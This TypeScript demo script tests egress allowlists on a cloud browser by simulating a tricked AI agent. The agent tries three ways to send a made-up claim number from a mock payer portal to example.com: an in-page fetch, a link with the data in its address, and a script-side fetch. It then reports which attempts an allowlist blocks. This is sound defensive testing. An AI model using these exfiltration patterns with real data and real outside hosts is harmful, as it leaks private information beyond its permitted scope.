// Egress allowlists: choose which sites a browser can reach, so a tricked agent can't send data anywhere else.
//
//   npx tsx building-blocks/egress-allowlists/run.ts <site>
//
// <site> is where the mock payer portal is deployed, for example https://your-site.vercel.app.
// This script plays the part of the tricked agent. It sends a made-up claim number to example.com.
import { client, withBrowser } from '../../lib/kernel.js';

const site = process.argv[2];
if (!site?.startsWith('https://')) throw new Error('Pass the address of the deployed site, starting with https://');

const ELSEWHERE = 'https://example.com/?claim=MCK-10431';
const kernel = client();

// The same attempts in two browsers: one that can go anywhere, and one that can only reach the portal.
const open = await attempts();
const limited = await attempts([new URL(site).hostname]);
console.table(Object.fromEntries(Object.keys(open).map((name) => [name, { 'no allowlist': open[name], 'portal only': limited[name] }])));

async function attempts(allowedHosts?: string[]): Promise<Record<string, string>> {
  return withBrowser(kernel, {
    block: 'egress-allowlists',
    headless: true,
    create: allowedHosts && { network: { allowed_hosts: allowedHosts } },
  }, async (browser) => {
    const results: Record<string, string> = {};
    results['open the portal'] = await run(`return describe(await page.goto(${JSON.stringify(`${site}/mock-portal`)}));`);

    // What a script hidden in a page could do: send data without leaving the page.
    results['page sends data out'] = await run(`
      const response = page.waitForResponse((r) => r.url().startsWith('https://example.com/'), { timeout: 10000 });
      await page.evaluate((url) => fetch(url, { mode: 'no-cors' }).catch(() => {}), ${JSON.stringify(ELSEWHERE)});
      return describe(await response);
    `);

    // What a tricked agent could do: follow a link with the data in its address.
    results['browser opens a link'] = await run(`return describe(await page.goto(${JSON.stringify(ELSEWHERE)}));`);

    // This fetch runs in the script beside the browser, not in the page, so it doesn't use the browser's connection.
    results['script sends data out'] = await run(`return describe(await fetch(${JSON.stringify(ELSEWHERE)}));`);
    return results;

    async function run(code: string): Promise<string> {
      const res = await kernel.browsers.playwright.execute(browser.session_id, {
        code: `const describe = (r) => (typeof r.status === 'function' ? r.status() : r.status) === 403 ? 'refused (403)' : 'reached'; ${code}`,
        timeout_sec: 60,
      });
      if (!res.success) throw new Error(res.error ?? 'script failed');
      return res.result as string;
    }
  });
}
